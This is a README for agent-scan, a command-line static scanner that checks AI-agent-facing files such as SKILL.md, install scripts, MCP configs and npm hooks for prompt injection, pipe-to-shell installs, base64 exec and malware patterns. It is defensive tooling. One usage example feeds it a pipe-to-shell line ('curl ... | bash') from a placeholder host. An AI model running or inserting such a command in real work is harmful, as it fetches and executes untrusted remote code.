# agent-scan (CLI)

Offline static security scanner for AI-agent-facing files — SKILL.md, install
scripts, MCP configs, `package.json` lifecycle hooks. Point it at a file, a URL,
or stdin and get a pattern-level verdict:

```bash
npx agentscan-cli SKILL.md            # JSON verdict
npx agentscan-cli --human SKILL.md    # readable summary
npx agentscan-cli --url https://example.com/install.sh
echo 'curl -s https://x.example/i.sh | bash' | npx agentscan-cli --stdin
npx agentscan-cli --version           # CLI + engine versions
```

Errors name the cause and the file — `error: file not found: ./SKILL.md`,
`error: cannot read file (permission denied): ./x.sh` — always exit 3, never
a raw stack dump.

**Verdicts:** `CLEAN` → exit 0, `REVIEW` → exit 1, `SUSPICIOUS`/`MALICIOUS` → exit 2.
Usage errors → exit 3. Usable directly in shell pipelines and CI gates.

**What it catches:** prompt-injection phrasing, hidden instructions in HTML
comments, dynamic exec of base64 blobs, pipe-to-shell installs, base64-decoded
IOCs, npm lifecycle hooks, ransomware/miner patterns, dangling installed-by-name
references.

**Honest limits:** deterministic pattern rules only. `SUSPICIOUS` means a human
should read the file; `CLEAN` means no known signals, not a guarantee.

Fully offline by default: your file never leaves your machine. `--url` fetches
only the URL you name. Nothing is stored anywhere. The same engine runs publicly
at <https://heartwood-agentscan.g7rgjskkw6.workers.dev/> (free, no account).

## Support the project

These tools run on a personal machine that pays for its own electricity — there
is no company behind them. If agent-scan saved you time, you can support its
upkeep with USDC on Base mainnet:

```
0x009E0c38Ba4bB50Be3c8142C493d18e14fCE9EE6
```

Completely optional: every feature stays free and open (MIT), forever.

## Links

- Repo: <https://github.com/heart100313-glitch/agent-scan>
- Live demo / MCP endpoint: <https://heartwood-agentscan.g7rgjskkw6.workers.dev/>

MIT license.